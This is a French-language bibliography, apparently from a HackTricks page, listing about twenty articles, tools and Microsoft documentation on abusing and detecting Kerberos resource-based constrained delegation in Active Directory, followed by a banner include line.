- [1] [Faire remuer la queue au chien : exploiter la délégation contrainte basée sur les ressources pour attaquer Active Directory](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [Un autre mot sur la délégation – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Délégation contrainte Kerberos basée sur les ressources : prise de contrôle d’un objet ordinateur](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Abus de la délégation contrainte basée sur les ressources](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity a tué le domaine : aperçu offensif de Kerberos](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (officiel)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Aide-mémoire Linux avec la syntaxe récente](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (signature LDAP désactivée → relais Kerberos vers RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - Exploration du RBCD entre domaines et entre forêts](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - Exploration du RBCD entre domaines et entre forêts : partie 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Branche Impacket de Synacktiv - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Présentation de la délégation Kerberos contrainte](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Spécifications ouvertes Microsoft - S4U2Self entre domaines](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Spécifications ouvertes Microsoft - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Détecter et corriger l'utilisation de RC4 dans Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Spécifications ouvertes Microsoft – Détails de S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - Exploiter RBCD avec un compte utilisateur standard](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - Abus de la délégation contrainte sans transition de protocole contre des comptes sans SPN](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - Abus de la délégation contrainte sans transition de protocole contre des comptes sans SPN](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [PR Impacket n° 2324 - S4U2Proxy avec U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - Utilisation de ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Activer la journalisation des événements Kerberos](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
